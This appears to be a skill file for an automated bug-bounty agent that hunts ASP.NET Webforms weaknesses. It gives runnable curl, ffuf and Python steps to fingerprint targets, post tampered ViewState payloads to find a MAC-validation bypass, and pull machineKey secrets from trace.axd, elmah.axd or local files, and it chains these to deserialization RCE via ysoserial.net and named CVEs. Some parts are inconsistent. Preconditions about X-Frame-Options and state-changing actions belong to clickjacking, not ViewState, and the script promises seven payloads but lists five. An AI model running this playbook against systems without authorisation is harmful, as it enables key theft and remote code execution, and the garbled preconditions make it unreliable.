---
name: hunt-aspnet
description: "Hunt ASP.NET-specific surface — ViewState deserialization (signed-only vs encrypted), machineKey recovery, dual-parser MAC-bypass anti-pattern, request-validator bypass, trace.axd/elmah.axd disclosure, load-balanced ViewState cross-node failures, SafeControl enumeration via reflection, customErrors mode=Off stack-trace leaks, classic Webforms .aspx/.asmx/.svc surface. Built for ASP.NET Webforms + WCF + SharePoint farms."
sources: github, authorized-engengagement
report_count: 1
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "ASP.NET Webforms detected via __VIEWSTATE, __VIEWSTATEGENERATOR, ASP.NET_SessionId cookies"
  - "IIS server with X-AspNet-Version header or Microsoft-IIS response"
  - "WCF .svc endpoints or SharePoint ToolPane.aspx accessible"
requires:
  - "target serves HTML with authenticated state-changing actions"
  - "machineKey recovery or ViewState parser differential confirmed"
skip_if:
  - "target is .NET Core/5+ (no X-AspNet-Version, no Webforms)"
  - "all sensitive pages return X-Frame-Options: DENY or CSP frame-ancestors 'none'"
related_skills:
  hunt-sharepoint: "SharePoint farms inherit ASP.NET anti-patterns, pivot for SP-specific chains"
  hunt-rce: "ViewState deserialization chains to RCE via ysoserial.net"
  hunt-file-upload: "Telerik RadAsyncUpload RCE path"

## GRAPH

### 1. FINGERPRINT
type: probe
action: "Detect ASP.NET version via headers or error page"
run: |
  curl -sI "https://$TARGET/" | grep -iE 'x-aspnet-version|x-powered-by: asp.net|server: microsoft-iis'
  # Or trigger 500: curl -s "https://$TARGET/$ENDPOINT" -d "__VIEWSTATE=AAAA&__VIEWSTATEGENERATOR=AAAA"
pass: "X-AspNet-Version present or SharePoint/IIS detected" → 2. LOCATE_FORMS
fail: "No ASP.NET signals" → 5. NOT_VULNERABLE
note: "Classic ASP.NET 4.x emits X-AspNet-Version; .NET Core/5+ does not"

### 2. LOCATE_FORMS
type: probe
action: "Find all __VIEWSTATE fields via spider"
run: |
  ffuf -w /usr/share/wordlists/api-endpoints.txt -u "https://$TARGET/FUZZ" -mc 200,301,302 | grep -i viewstate
  # Or grep: curl -s "https://$TARGET/" | grep -oE "name=\"__VIEWSTATE\" value=\"[^"]+\""
pass: "At least one __VIEWSTATE field found" → 3. CHECK_ENCRYPTION
fail: "No ViewState forms found" → 5. NOT_VULNERABLE
note: "Each form is a potential deserialization sink"

### 3. CHECK_ENCRYPTION
type: detect
action: "Check __VIEWSTATEENCRYPTED value in form HTML"
run: |
  curl -s "https://$TARGET/$ENDPOINT" | grep -oE "name=\"__VIEWSTATEENCRYPTED\" value=\"[^"]*\""
pass: "value=\"\" (empty) → signed-only, exploitable with key" → 4. PARSER_DIFF
fail: "value contains ciphertext" → 6. NEEDS_KEYS
note: "Empty field = signed-only ViewState, encrypted field requires both keys"

### 4. PARSER_DIFF
type: probe
action: "Test 7 payload shapes to find parser differential"
run: |
  python3 - << 'PY'
import requests, re, json
S = requests.Session(); S.verify = False
r = S.get("https://$TARGET/$ENDPOINT")
real_vs = re.search(r'name="__VIEWSTATE" value="([^"]+)', r.text).group(1)
real_vsg = re.search(r'name="__VIEWSTATEGENERATOR" value="([^"]+)', r.text).group(1)
for label, vs in [
    ("trivial", "AAAA"),
    ("real", real_vs),
    ("flipped", real_vs[:50] + "X" + real_vs[51:]),
    ("xml", "<xss/>"),
    ("los", "/wEPDwUKMTcxNzgyOTQwMmRkkz9p4lzA" + "A"*50),
]:
    r = S.post("https://$TARGET/$ENDPOINT", data={"__VIEWSTATE": vs, "__VIEWSTATEGENERATOR": real_vsg})
    body = r.text[:500]
    print(f"{label}: {r.status_code} - {body}")
PY
pass: "Different parser path found (invalid vs validation error)" → 7. WRITE_FINDING
fail: "All payloads same parser path" → 6. NEEDS_KEYS
note: "XML-shaped hits legacy parser BEFORE MAC check"

### 5. NOT_VULNERABLE
 type: report
severity: none
action: "Page is protected or not ASP.NET target"
run: "echo 'ASP.NET surface not found or hardened'"
note: "Record and move on"

### 6. NEEDS_KEYS
 type: probe
action: "Recover machineKey from web.config or disclosure"
run: |
  curl -s "https://$TARGET/trace.axd" | grep -i "machineKey" || \
  curl -s "https://$TARGET/elmah.axd" | grep -i "validationKey" || \
  grep -R "machineKey" /opt/bounty/targets/$TARGET/ -h
pass: "validationKey/decryptionKey found" → 7. WRITE_FINDING
fail: "Keys not found" → 8. LOW_FINDING
note: "Signed-only ViewState requires key for exploitation"

### 7. WRITE_FINDING
 type: report
severity: Medium
title: "ASP.NET ViewState deserialization — {endpoint}"
evidence:
  - "screenshot of __VIEWSTATEENCRYPTED empty field"
  - "parser differential output showing different error messages"
  - "machineKey recovered from configuration disclosure"
note: "Severity: Critical if SharePoint ToolPane or Telerik present; Medium otherwise"

### 8. LOW_FINDING
 type: report
severity: Low
action: "Primitive detected but not exploitable without keys"
run: "Document signed-only ViewState without key recovery"

## VALIDATION

Before reporting, confirm ALL three:
1. The target page contains __VIEWSTATE with empty __VIEWSTATEENCRYPTED field indicating signed-only mode
2. Parser differential demonstrates legacy ObjectStateFormatter path bypassing MAC validation
3. MachineKey or validationKey is recoverable via separate finding (web.config disclosure, trace.axd, GitHub leak)

False positives:
- .NET Core/5+ apps (no X-AspNet-Version, no ViewState)
- ViewState present but encrypted (requires both keys)
- Signed-only ViewState without recoverable key (Low severity only)

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| Signed-only ViewState + SharePoint ToolPane | hunt-sharepoint | CVE-2025-53770 ToolShell RCE chain |
| Telerik WebResource.axd with leaked keys | hunt-file-upload | CVE-2017-11317/2019-18935 RCE |
| ViewState parser bypass + machineKey | hunt-rce | ysoserial.net TypeConfuseDelegate RCE |
| trace.axd/elmah.axd disclosure | hunt-ntlm-info | AD topology via IIS NTLM |

## REFERENCES

- "ASP.NET ViewState Security" Microsoft Docs
- "CVE-2025-53770 ToolShell" SharePoint vulnerability database
- "CVE-2017-11317 Telerik RCE" NVD entry
- "CVE-2019-18935 Telerik RCE" NVD entry
- "ysoserial.net" deserialization payload generator
- "hunt-sharepoint" skill for SharePoint-specific chains
- "hunt-rce" skill for generic RCE chains
- "hunt-file-upload" skill for upload handler RCE
- "hunt-ntlm-info" skill for IIS NTLM info disclosure